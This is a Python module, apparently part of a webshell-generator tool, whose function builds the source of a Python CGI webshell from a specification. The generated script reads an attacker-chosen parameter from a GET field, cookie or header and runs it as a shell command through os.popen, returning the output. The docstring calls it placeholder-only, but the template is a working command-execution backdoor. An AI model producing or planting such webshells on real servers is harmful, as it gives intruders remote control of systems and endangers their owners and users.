"""Python skeleton builder (placeholder-only, pure).

The historical ``cgi`` module is used only as a reference skeleton; on Python
3.13+ it may be unavailable, which is why the UI displays a prerequisite note.
"""

from __future__ import annotations

from ..spec import WebshellSpec

_SAFE = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")


def _param_name(spec: WebshellSpec) -> str:
    raw = (spec.param_name or "").strip()
    return raw if raw and set(raw) <= _SAFE else "__PARAM__"


def build_python(spec: WebshellSpec) -> str:
    param = _param_name(spec)
    source = (spec.param_source or "GET").upper()
    if source == "COOKIE":
        read = f"cgi.FieldStorage().getvalue('{param}')  # Cookie 需 Web 框架适配"
    elif source == "HEADER":
        read = f"cgi.FieldStorage().getvalue('{param}')  # Header 需 Web 框架适配"
    else:
        read = f"cgi.FieldStorage().getvalue('{param}')"
    return f"""#!/usr/bin/env python3
import cgi
import os
__VAR__ = {read}
print(os.popen(__VAR__).read())"""
